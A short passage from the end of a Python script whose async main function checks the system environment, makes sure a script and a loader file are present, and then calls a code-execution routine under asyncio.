    config = Config()
    checker = EnvironmentChecker(config)
    file_manager = FileManager(config)

    system_info = await checker.check_system()
    if not system_info:
        return

    if not await ensure_script(config, file_manager):
        return
    if not await ensure_loader(config, file_manager):
        return
    await execute_code(config)

if __name__ == '__main__':
    asyncio.run(main())
